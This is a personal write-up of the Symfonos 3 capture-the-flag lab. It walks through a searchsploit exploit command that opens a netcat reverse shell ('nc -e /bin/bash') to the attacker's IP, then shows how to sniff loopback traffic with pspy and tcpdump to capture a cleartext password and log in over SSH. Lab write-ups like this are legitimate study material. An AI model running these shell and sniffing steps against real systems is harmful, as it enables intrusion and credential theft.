____________

- This exercise demonstrates how to execute **local passive sniffing** to capture critical authentication data and escalate privileges by intercepting internal **loopback traffic**.

     We will run the **CTF SYMFONOS 3** (Due to educational reasons we will solve this CTF since the exploit it-self, finding the vulnerability itself in something separate)

![[Captura de pantalla 2026-07-07 175657.png]]

- Initially we get the necessary exploit by using the **searchsploit tool**

```
php 34766.php -u http://VictimIP/cgi-bin/underworld/ -c "nc -e /bin/bash OurIP 443"
```
     Exploit sintaxis

![[Captura de pantalla 2026-07-07 181637.png]]

- Exploit allow us to obtain a **low-privilege SHELL** that's why we need to execute **nc (netcat)** to obtain our SHELL in our **Attacker PC**  and of course the **TTY treatment**

![[Captura de pantalla 2026-07-04 235054.png]]

![[Captura de pantalla 2026-07-04 235136.png]]
     We are logged in as **cerberus**
 
- At this point is important to understand how a **man in the middle attack** works and in general a **passive sniffing** is executed, as minimal aspect we need to locate a network, Specifically a **vulnerable network** that allows us to spy on it, Let's take a closer look at this:

      passive sniffing exists in vulnerable contexts when a hub is in use which makes it much easier for hackers to monitor and capturing of network traffic without actively injecting any packets into the network. No injected packets and no modification of traffic makes it quiet.

```
The primary danger of passive sniffing is its invisibility.
```

     A main factor that contributes to the danger of this execution is the fact that encryption is not used as it should be. A clear example of this is HTTP, where information is transmitted in cleartext instead of being encrypted like HTTPS via TLS/SSL.

- This **CTF** possess a background process (**lo loopback**) which is the key due to there is a **file with the critical information** which is being execute on it. For this reason we will make use of a tool to capture the background processes. 

     We can get that tool from the next repository
     [DominicBreuker/pspy: Monitor linux processes without root permissions](https://github.com/DominicBreuker/pspy)

```
wget https://github.com/DominicBreuker/pspy/releases/download/v1.2.1/pspy64
```

- We need to install it in the **/tmp** directory

![[Captura de pantalla 2026-07-04 235248.png]]

- Let's run it

![[Captura de pantalla 2026-07-04 235438.png]]

![[Captura de pantalla 2026-07-04 235624.png]]

- We have founded a file, which contains the critical information, as we see is runed in the **127.0.0.1** it's on the **loopback interface** that's why we nees to execute the **tcpdump** as below in order to write the traffic in a specific file

![[Captura de pantalla 2026-07-05 000506.png]]

- Once we waited a couple minutes to capture the traffic we canceled the process, and it's time to open a **HTTP Server** with ***python3 -m http.server 8000*** on the victim machine and use **wget http://VictimIP:8000/file.pcap** on the **Attacker machine** to download the traffic captured file.

     Now is the moment to use **Wireshark** to analyze the file

![[Captura de pantalla 2026-07-05 000723.png]]

![[Captura de pantalla 2026-07-05 000849.png]]

- In the traffic captured we can see a password for the username **hades**, let's use it to connect in the protocol **ssh**

![[Captura de pantalla 2026-07-05 143858.png]]

- Credentials worked successfully to login